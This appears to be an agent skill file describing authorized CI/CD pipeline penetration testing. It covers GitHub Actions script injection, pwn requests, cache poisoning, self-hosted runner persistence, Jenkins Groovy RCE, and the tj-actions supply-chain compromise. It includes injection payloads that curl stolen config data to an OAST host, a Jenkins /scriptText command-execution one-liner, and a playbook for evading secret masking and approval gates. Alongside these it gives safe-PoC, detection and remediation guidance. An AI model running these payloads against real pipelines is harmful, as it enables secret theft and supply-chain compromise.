---
name: godmode-cicd-pipeline
description: "CI/CD pipeline exploitation for authorized assessments of GitHub Actions, GitLab CI, Jenkins, and Azure DevOps: poisoned pipeline execution (PPE), GitHub Actions script injection via untrusted ${{ github.* }} input, pwn requests (pull_request_target / workflow_run checking out and running fork code with secrets), self-hosted runner abuse and persistence, artifact/cache poisoning as a code-exec primitive, Jenkins Script Console / Groovy RCE and unauthenticated access, GitLab CI .gitlab-ci.yml abuse, and compromised third-party Actions (tj-actions/changed-files CVE-2025-30066, reviewdog CVE-2025-30154, Shai-Hulud worm propagation). Load when reviewing or testing CI workflows, a repo's .github/workflows, a Jenkins/GitLab/Azure pipeline, or self-hosted runners."
version: "1.2.0"
last_verified: "2026-12-25"
category: cicd
surface: "CI/CD pipelines (GitHub Actions, GitLab CI, Jenkins, Azure DevOps)"
severity: critical
difficulty: advanced
triggers:
  - "ci/cd pentest"
  - "github actions injection"
  - "pull_request_target"
  - "poisoned pipeline execution"
  - "ppe"
  - "pwn request"
  - "self-hosted runner abuse"
  - "jenkins script console rce"
  - "gitlab ci exploit"
  - "workflow injection"
tags:
  - cicd
  - github-actions
  - jenkins
  - supply-chain
  - pipeline
mitre:
  - T1195.002
  - T1053
  - T1078
  - T1610
cwe:
  - CWE-94
  - CWE-78
  - CWE-829
owasp:
  - "A08:2021"
  - "CICD-SEC-1"
  - "CICD-SEC-4"
capec:
  - CAPEC-242
tools:
  - gato
  - poutine
  - gh
  - nuclei
prerequisites:
  - godmode-rules-of-engagement
related:
  - godmode-cicd-secrets
  - godmode-supply-chain
  - godmode-rce
authorization: required
sources:
  - title: "GitHub Security Lab — Keeping your GitHub Actions and workflows secure: Preventing pwn requests"
    url: "https://securitylab.github.com/research/github-actions-preventing-pwn-requests/"
    kind: research
  - title: "GitHub Security Lab — GitHub Actions: new patterns and mitigations (artifact/cache poisoning)"
    url: "https://securitylab.github.com/resources/github-actions-new-patterns-and-mitigations/"
    kind: research
  - title: "GitHub Docs — Securely using pull_request_target"
    url: "https://docs.github.com/en/actions/reference/security/securely-using-pull_request_target"
    kind: docs
  - title: "OWASP Top 10 CI/CD Security Risks"
    url: "https://owasp.org/www-project-top-10-ci-cd-security-risks/"
    kind: standard
  - title: "Adnan Khan — The Monsters in Your Build Cache: GitHub Actions Cache Poisoning"
    url: "https://adnanthekhan.com/2024/05/06/the-monsters-in-your-build-cache-github-actions-cache-poisoning/"
    date: "2024-05"
    kind: research
  - title: "JFrog Security Research — pull_request_target Exploitation (Part 1)"
    url: "https://research.jfrog.com/post/part-1-pull-request-target-exploitation/"
    kind: research
  - title: "GitHub Security Lab — GHSL-2024-168 (Stencil, PPE)"
    url: "https://securitylab.github.com/advisories/GHSL-2024-168_Stencil/"
    date: "2024"
    kind: advisory
  - title: "Praetorian — Gato (GitHub Actions attack toolkit)"
    url: "https://github.com/praetorian-inc/gato"
    kind: tool
  - title: "CISA — Supply-chain compromise of tj-actions/changed-files (CVE-2025-30066)"
    url: "https://www.cisa.gov/news-events/alerts/2025/03/18/supply-chain-compromise-third-party-github-action-cve-2025-30066"
    date: "2025-03"
    kind: advisory
  - title: "Unit 42 — GitHub Actions supply-chain attack: tj-actions / reviewdog (CVE-2025-30066 / 30154)"
    url: "https://unit42.paloaltonetworks.com/github-actions-supply-chain-attack/"
    date: "2025-03"
    kind: research
  - title: "Wiz — tj-actions/changed-files supply-chain attack incident"
    url: "https://threats.wiz.io/all-incidents/tj-actionschanged-files-supply-chain-attack"
    date: "2025-03"
    kind: research
  - title: "StepSecurity — tj-actions/changed-files is compromised (tags re-pointed; SHA pinning protected users)"
    url: "https://www.stepsecurity.io/blog/harden-runner-detection-tj-actions-changed-files-action-is-compromised"
    date: "2025-03"
    kind: research
  - title: "zizmor — static analysis for GitHub Actions security"
    url: "https://github.com/woodruffw/zizmor"
    kind: tool
---

# CI/CD Pipeline Exploitation — Methodology

CI/CD is the softest high-value target in most orgs: pipelines run attacker-influenced code with production credentials, write to artifact registries, and hold cloud federation. The recurring root cause is **poisoned pipeline execution (PPE)** — getting your code to run inside a privileged pipeline context. From there it's secrets, cloud, and the software supply chain. This skill covers the four major platforms and the primitives that recur across all of them.

> **Authorization:** Pipeline attacks touch production credentials, package registries, and deploy targets. Only test repos/pipelines in a written scope, prefer a *canary* (benign callback, `env` exfil to a collaborator you control) over touching real deploy targets, and never publish artifacts or push to protected branches without explicit approval. Many bug-bounty programs scope CI separately. See `godmode-rules-of-engagement`.

## Quick Workflow

1. **Map the pipelines.** Enumerate workflow files, triggers, runner types, and where secrets/OIDC are used.
2. **Find attacker-controllable input** reaching a privileged run: fork PRs, issue/comment triggers, untrusted `${{ github.* }}` fields, downloaded artifacts.
3. **Pick the PPE class:** direct (you can edit the pipeline file in a branch that runs) or indirect (injection / pwn request from a fork).
4. **Get execution in the privileged context**, then enumerate the runner (env, tokens, OIDC) — hand off to `godmode-cicd-secrets`.
5. **Prove impact safely** (callback / print a redacted secret fingerprint), document trigger + file + line, remediate.

---

## Reconnaissance & Surface Mapping

```bash
# Enumerate workflows, triggers, runners, and third-party actions across an org/repo
gato enumerate -t <org>                       # self-hosted runners, secrets, injectable workflows
gato enumerate -r <org>/<repo>
poutine analyze_repo <org>/<repo>             # OpenSSF scanner for CI/CD misconfig & injection

# Manual map (GitHub)
ls .github/workflows/ && cat .github/workflows/*.yml
# triggers worth flagging:  pull_request_target, workflow_run, issue_comment, issues,
#                           schedule, workflow_dispatch; and `runs-on: self-hosted`
grep -rEn 'pull_request_target|workflow_run|issue_comment|self-hosted|\$\{\{ *github\.' .github/
```

**Trigger risk ranking (GitHub Actions):**

| Trigger | Runs fork code? | Has secrets/write token? | Risk |
|---|---|---|---|
| `pull_request` | yes (fork head) | **no** by default (read token, no secrets) | low (safe-by-design) |
| `pull_request_target` | if it checks out PR head | **yes** (base-repo secrets + write token) | **critical** |
| `workflow_run` | consumes prior-run artifacts | yes | **critical** (artifact poisoning) |
| `issue_comment` / `issues` | attacker text | yes | high (injection) |
| direct push to branch w/ workflow | yes | yes | critical (direct PPE) |

---

## Exploitation

### GitHub Actions — script injection via untrusted input

When a workflow interpolates attacker-controlled `${{ ... }}` context directly into a `run:` shell step, the value is substituted *before* the shell runs — so shell metacharacters execute. Injectable fields include PR/issue **title, body, branch name**, `head_ref`, commit message, and review body.

```yaml
# VULNERABLE step — attacker sets a PR title of:  a"; curl https://cb.oast.site?x=$(cat $HOME/.config/...|base64); echo "
- name: greet
  run: echo "Thanks for PR: ${{ github.event.pull_request.title }}"
#         ^ interpolated verbatim into the shell -> arbitrary command execution on the runner
```

```yaml
# Safe demonstration payload (authorized): prove execution with a benign callback, no secret theft
# PR branch name:  $(curl -s https://<your-collab>.oast.site/pwn)
```

Fix pattern (for the report): pass through `env:` and reference `"$VAR"`, never inline `${{ }}` into `run:`.

### GitHub Actions — pwn requests (pull_request_target / workflow_run)

`pull_request_target` runs in the **base** repo's privileged context (secrets + a read/write `GITHUB_TOKEN`) but is triggered by **fork** PRs. If such a workflow checks out and then builds/runs the PR head, fork code executes with full secrets — the classic "pwn request."

```yaml
# VULNERABLE: privileged context + checkout of untrusted PR head + run
on: pull_request_target
jobs:
  build:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
        with: { ref: ${{ github.event.pull_request.head.sha }} }   # fork code
      - run: npm ci && npm test        # <- runs attacker package.json scripts WITH secrets
```

A fork PR that adds a malicious `preinstall`/`postinstall` script, a `Makefile` target, a `pre-commit` hook, or a test that reads `env` then achieves RCE in the privileged runner. Real cases: GHSL-2024-168 (Stencil) and GHSA-cprm-c872-3fw7 (sdkman-cli) where PR code ran right after checkout. **workflow_run** variant: a low-priv `pull_request` run uploads a poisoned **artifact**, and a privileged `workflow_run` job downloads and executes it (see GitHub Security Lab "new patterns").

> Note: GitHub now ships a default event policy that **blocks `pull_request_target` from fork PRs in public repos** unless opted in (enforcement rolling out around Dec 2026). Confirm the target repo's policy and GHES version — older/self-hosted and opted-in repos remain exploitable.

### GitHub Actions — artifact & cache poisoning as code-exec

Caches are keyed largely by branch; an unprivileged workflow on a fork/feature branch can write a cache entry that a privileged workflow later restores and executes (poisoned toolchain/dependency). Adnan Khan (2024) demonstrated lateral movement from unprivileged → privileged workflows this way; a poisoned cache can even pass SLSA provenance because provenance signs the build, not the restored cache.

```bash
# Concept: unprivileged job restores/saves a cache key that a privileged job trusts.
# Poison the cached artifact (e.g. a built binary / node_modules) -> executed in the privileged run.
# GitHub later restricted post-job cache writes; verify the platform version still allows the path.
```

### Self-hosted runner abuse & persistence

Self-hosted runners (especially on public repos) are a prime target: by default they are **non-ephemeral**, so a single malicious job can persist on the host, steal other jobs' secrets, and pivot into the internal network.

```bash
# Detect self-hosted runners in workflows
grep -rn 'runs-on:.*self-hosted' .github/
# Once you have job execution on a self-hosted runner (via any PPE above):
id; hostname; env                      # often a non-ephemeral VM on the corp network
ls -la /home/*/actions-runner/         # runner install; .credentials, _work/ with other repos' data
# Enumerate the internal network / cloud metadata from the runner (hand to godmode-cicd-secrets)
```

Non-ephemeral runners let an attacker drop a background process that captures subsequent jobs. Recommend ephemeral (just-in-time) runners in the report.

### Jenkins — Script Console / Groovy RCE

Jenkins is a perennial RCE target. The **Script Console** (`/script`) runs arbitrary Groovy as the Jenkins user; `/scriptText` is the scriptable form. Unauthenticated/weakly-authed Jenkins, or a user with Overall/Administer (or Job/Configure for build-step injection), yields RCE.

```bash
# Unauthenticated check
curl -s http://<jenkins>/whoAmI/ ; curl -s http://<jenkins>/script   # 200 = console reachable

# Groovy RCE via scriptText (authorized)
curl -s -u user:token --data-urlencode \
  'script=println "id".execute().text' http://<jenkins>/scriptText
```

Other Jenkins paths: pipeline (`Jenkinsfile`) injection, build-parameter injection, credential dumping via Groovy (`com.cloudbees.plugins.credentials`), and the well-known CVE-2024-23897 (CLI arbitrary file read) — verify version against the advisory.

### GitLab CI & Azure DevOps

- **GitLab CI:** `.gitlab-ci.yml` runs on shared/specific runners with CI/CD variables; MR pipelines from forks and `rules`/`when` misconfig create PPE. Protected variables leak to unprotected branches if not scoped. Group/project runners can be abused like self-hosted runners.
- **Azure DevOps:** YAML pipelines, "Settable at queue time" variables, and the classic `pr` trigger on public projects allow fork-PR execution; service connections are the high-value secret.

### Compromised third-party Actions (the supply-chain PPE)

The pipeline's own code can be fine while a *referenced action* is backdoored — the 2025 class. **tj-actions/changed-files (CVE-2025-30066)** is the canonical write-up (other cicd/supply-chain skills link here). Using a PAT assessed to have been leaked by the earlier **reviewdog/action-setup (CVE-2025-30154)** compromise, the attacker **re-pointed almost every existing version tag** of `changed-files` (v1 … v45, and `v35`/`v44`-style tags) to a single malicious commit (`0e58ed8…`). That commit dumped each runner's secrets — a base64 memory-dump of the runner process — into the **public build log** across ~23,000 repos (StepSecurity). **Key accuracy point:** only repos that referenced the action by a **mutable or version tag** ran the malicious commit. Repos that pinned to a **full commit SHA were not affected**, because the pinned SHA still resolved to the original clean commit — StepSecurity and GitHub both cite SHA pinning as the effective mitigation. The reviewdog link was **PAT theft**, not a nested-action chain executing inside consumers. **Shai-Hulud** (npm worm, Sep & Nov 2025) extends this into CI: on install it wrote a malicious GitHub Actions workflow into victim repos to exfiltrate secrets and clone private repos.

```bash
# Audit for mutable-tag action references (the exposure) and known-bad actions
grep -rEn 'uses: *[^@]+@(v[0-9]+|main|master)' .github/workflows/     # tag/branch pin = re-tag risk
grep -rEn 'tj-actions/|reviewdog/action-' .github/workflows/          # the 2025 compromised set
# A pinned SHA is safe only if that SHA is clean — verify against the advisory, not the tag.
# Detect log-dump exfil pattern in run logs (authorized): a step printing a base64 blob of /proc memory.
```

Report pattern: every `uses:` on a mutable tag is a standing supply-chain exposure; the fix is commit-SHA pinning + an org allowlist + `zizmor`/`poutine` in CI.

---

## Command Arsenal

The blocks above cover the common path. The **full, copy-paste arsenal** — org/repo enumeration (`gato`, `poutine`, `zizmor`, `gh` + `grep` recipes per trigger), the complete script-injection field list and safe-callback payloads, pwn-request and `workflow_run`/artifact-poisoning exploit shapes, cache-poisoning steps, self-hosted-runner takeover and persistence commands, the Jenkins `/script`/`/scriptText`/`/cli` + credential-dump set, GitLab CI and Azure DevOps abuse, and the compromised-action audit — is in [`arsenal.md`](arsenal.md). Load it for the full set for a specific platform or PPE class.

Minimum high-signal set:
```bash
gato enumerate -t <org>                                              # runners, secrets, injectable workflows
poutine analyze_repo <org>/<repo>; zizmor .github/workflows/         # injection + misconfig
grep -rEn 'pull_request_target|workflow_run|issue_comment|self-hosted|\$\{\{ *github\.(event|head_ref)' .github/
curl -s -u user:token --data-urlencode 'script=println "id".execute().text' http://<jenkins>/scriptText
# on a runner you reached (PPE): id; hostname; env   -> hand to godmode-cicd-secrets
```

## Bypass Playbook

CI exploitation routinely steps around a guard — a trigger restriction, a secret mask, an approval gate. Each lever below ties to the control it defeats and the observable; the **full playbook** (branch/CODEOWNERS/environment-gate evasion, log-mask bypass, GitHub's 2026 fork-`pull_request_target` default, `zizmor`/CodeQL blind spots) is in [`bypasses.md`](bypasses.md).

- **`pull_request` has no secrets** by design. *Bypass:* move the attack to `pull_request_target`/`workflow_run`/`issue_comment` which *do* carry secrets — or chain a low-priv `pull_request` run that poisons a cache/artifact a privileged job later trusts. *Observable:* privileged workflow runs triggered by fork activity.
- **Secret masking** in logs is a literal string match. *Bypass:* transform the secret (base64/split/reverse/`sha256`) before printing, or dump process memory (the tj-actions technique) — the masker never sees the literal. *Observable:* high-entropy/base64 blobs in logs; a step reading `/proc/*/maps`.
- **Environment protection / required reviewers** gate deploy jobs. *Bypass:* target a job that touches secrets *before* the gate, or an auto-approved path (bot reviewer, `workflow_run` that inherits approval); don't fight the gate, go around it. *Observable:* secret use in un-gated jobs.
- **Commit-SHA pinning** stops re-tag attacks (it protected consumers in the tj-actions incident). *Bypass (defender-relevant):* a pinned SHA that is itself malicious still runs (pinning ≠ vetting); and a **transitive/nested** action can be tag-pinned even when the top-level `uses:` is SHA-pinned, so a re-tag of that nested action still executes — audit the whole tree, not just the top reference. *Observable:* an action resolving to an unexpected commit; nested `uses:` on mutable tags.

---

## Current Techniques & Recent CVEs

| Date | Technique / CVE | Applies to | Notes / Source |
|---|---|---|---|
| 2025-03 | **tj-actions/changed-files — CVE-2025-30066** (enabled by reviewdog/action-setup **CVE-2025-30154**) re-tagged to dump runner secrets to public build logs across 23k+ repos | repos using the action on a mutable tag | Both in CISA KEV; pin to SHA + rotate; Unit 42 / Wiz |
| 2025-09/11 | **Shai-Hulud worm** — npm postinstall writes a malicious GitHub Actions workflow into victim repos, exfiltrates secrets + clones private repos; 2.0 added destructive fallback | CI reachable from compromised npm deps | Rotate npm/PAT/SSH; Unit 42 / Trend Micro |
| 2024-05 | **GitHub Actions cache poisoning** → privileged code exec / provenance bypass | repos sharing caches across trust levels | Adnan Khan; GitHub later limited post-job writes |
| 2024 | **GHSL-2024-168 (Stencil), GHSA-cprm-c872-3fw7 (sdkman-cli)** PPE via PR code run after checkout | workflows running untrusted PR head w/ secrets | GitHub Security Lab / JFrog |
| 2024-01 | **CVE-2024-23897** Jenkins CLI arbitrary file read (→ secret/credential disclosure, chainable to RCE) | Jenkins < 2.442 / LTS < 2.426.3 | verify version vs. advisory |
| 2026 | **Default block of `pull_request_target` from forks in public repos** (opt-in to keep) | GitHub.com public repos | shrinks the pwn-request surface; check repo policy |
| ongoing | **Non-ephemeral self-hosted runners** = persistence + cross-job secret theft | public repos with self-hosted runners | recommend JIT/ephemeral runners |
| ongoing | **Artifact poisoning via workflow_run** downloading untrusted prior-run artifacts | privileged consumer workflows | GitHub Security Lab "new patterns" |

Confirm every CVE's affected versions against the vendor advisory before asserting applicability.

## Proving Impact (Safe PoC)

- **Callback, not theft.** Prove execution with a benign out-of-band callback (`curl https://<collab>.oast.site/$(hostname)`), or print a **non-reversible fingerprint** of a secret (`echo $SECRET | sha256sum | cut -c1-8`) — never the secret itself.
- **No real deploys / publishes.** Do not push to protected branches, publish packages, or touch production deploy targets to "prove it."
- **Scope the canary.** For cache/artifact poisoning, drop a harmless marker file the privileged job will surface; show it ran, don't ship malware.
- Record the **exact trigger, workflow file, and line**, plus which secrets/OIDC the context exposes — that's the finding and the fix.

## Detection / Defender View

- **GitHub:** audit workflow runs on `pull_request_target`/`workflow_run`; alert on fork-PR edits to `.github/workflows`; monitor `GITHUB_TOKEN` write actions and OIDC token requests from PR-triggered runs; watch for unexpected outbound from runners.
- **Runner telemetry:** on self-hosted runners, EDR for new persistent processes, outbound to OAST domains, reads of `_work/` across repos, access to `169.254.169.254`.
- **Jenkins:** access logs for `/script`, `/scriptText`, `/cli`; new/modified jobs; Groovy executions; auth on the whole instance.
- **Cache/artifact:** anomaly on cache keys written by low-trust branches and restored by release jobs; artifact size/content changes between runs.
- **Hunt:** workflows that `checkout` a PR `head.sha` then `run` build/test with `secrets:`; interpolated `${{ github.event.* }}` in `run:` steps; `uses:` references on **mutable tags**, and any action whose resolved commit changed unexpectedly (the tj-actions re-tag pattern); base64/memory-dump blobs in build logs; a new `.github/workflows/*.yml` appearing from an automated commit (Shai-Hulud).

## Remediation

- **Never run untrusted code with secrets.** Keep fork-PR validation on `pull_request` (no secrets). If `pull_request_target` is required, **do not check out the PR head**; if you must, split into a safe unprivileged build + a privileged step that only consumes vetted outputs, behind a maintainer approval gate (`environment` protection).
- **Kill script injection.** Pass untrusted context via `env:` and quote `"$VAR"`; never inline `${{ github.event.* }}` into `run:`. Use `actions/github-script` with arguments, or `zizmor`/`poutine`/CodeQL Actions queries in CI.
- **Least-privilege tokens.** Set `permissions:` to the minimum (default to `contents: read`); restrict `id-token: write`.
- **Pin actions to commit SHAs**, not tags (this protected consumers in the tj-actions incident); allowlist actions org-wide; **audit nested/transitive actions too** (a SHA-pinned top-level action can still call a tag-pinned nested action) and rotate any secret a compromised action could have seen. Run `zizmor`/`poutine` and watch GitHub/CISA advisories for compromised actions.
- **Ephemeral self-hosted runners** (JIT), isolated from the corp network and from public-repo workflows; never use self-hosted runners on public repos without hardening.
- **Scope caches/artifacts** by trust level; don't let PR workflows write caches/artifacts that release workflows consume.
- **Jenkins:** require auth everywhere, disable/lock the Script Console, use folders + least-privilege, keep plugins patched.

## Engagement Cheatsheet

```bash
# 1. Enumerate
gato enumerate -t <org>; poutine analyze_repo <org>/<repo>; grep -rEn 'pull_request_target|workflow_run|self-hosted|\$\{\{ *github\.' .github/
# 2. Pick PPE: injection (${{ github.event.* }} in run:) or pwn request (checkout PR head + run + secrets)
# 3. Deliver via fork PR / crafted title / poisoned artifact; benign OAST callback
# 4. On the runner: id; env; look for OIDC + tokens (-> godmode-cicd-secrets)
# 5. Jenkins: curl .../scriptText  script=println "id".execute().text
# 6. Prove safely, document trigger+file+line, remediate
```

## Pitfalls & OPSEC

- `pull_request` (no suffix) does **not** expose secrets to fork code — don't report it as a secret-exfil bug; the danger is `pull_request_target`/`workflow_run`.
- GitHub's 2026 default policy may already block fork `pull_request_target` on public repos — verify before assuming exploitability; GHES and opted-in repos differ.
- Injection requires the field to hit a `run:`/eval sink unquoted — a value only used in `if:`/`env:` referenced as `"$VAR"` is usually safe.
- Cache-write-after-job was restricted by GitHub; confirm the platform version still permits the poisoning path.
- CI runs are **loud and logged** — your PR, callback domain, and runner commands are all recorded; coordinate noisy tests with the client.
- Don't exfiltrate real secrets to prove a point; a fingerprint or callback is sufficient and keeps you in scope.

## Key References

- CWE-94 (code injection), CWE-78 (OS command injection), CWE-829 (untrusted inclusion); OWASP A08:2021; OWASP CI/CD Top 10 (CICD-SEC-1 Insufficient Flow Control, CICD-SEC-4 Poisoned Pipeline Execution); CAPEC-242; ATT&CK T1195.002, T1053, T1078.
- GitHub Security Lab — Preventing pwn requests — https://securitylab.github.com/research/github-actions-preventing-pwn-requests/
- GitHub Security Lab — New patterns & mitigations — https://securitylab.github.com/resources/github-actions-new-patterns-and-mitigations/
- GitHub Docs — Securely using pull_request_target — https://docs.github.com/en/actions/reference/security/securely-using-pull_request_target
- OWASP Top 10 CI/CD Security Risks — https://owasp.org/www-project-top-10-ci-cd-security-risks/
- Adnan Khan — GitHub Actions cache poisoning — https://adnanthekhan.com/2024/05/06/the-monsters-in-your-build-cache-github-actions-cache-poisoning/
- JFrog — pull_request_target exploitation — https://research.jfrog.com/post/part-1-pull-request-target-exploitation/
- CISA — tj-actions/changed-files CVE-2025-30066 — https://www.cisa.gov/news-events/alerts/2025/03/18/supply-chain-compromise-third-party-github-action-cve-2025-30066 ; Unit 42 — https://unit42.paloaltonetworks.com/github-actions-supply-chain-attack/ ; Wiz incident — https://threats.wiz.io/all-incidents/tj-actionschanged-files-supply-chain-attack ; StepSecurity — https://www.stepsecurity.io/blog/harden-runner-detection-tj-actions-changed-files-action-is-compromised
- Tools: Gato https://github.com/praetorian-inc/gato · poutine https://github.com/boostsecurityio/poutine · zizmor https://github.com/woodruffw/zizmor
- Companion files in this skill: [`arsenal.md`](arsenal.md) (full command set per platform/PPE class) · [`bypasses.md`](bypasses.md) (trigger/mask/gate/pin evasion).
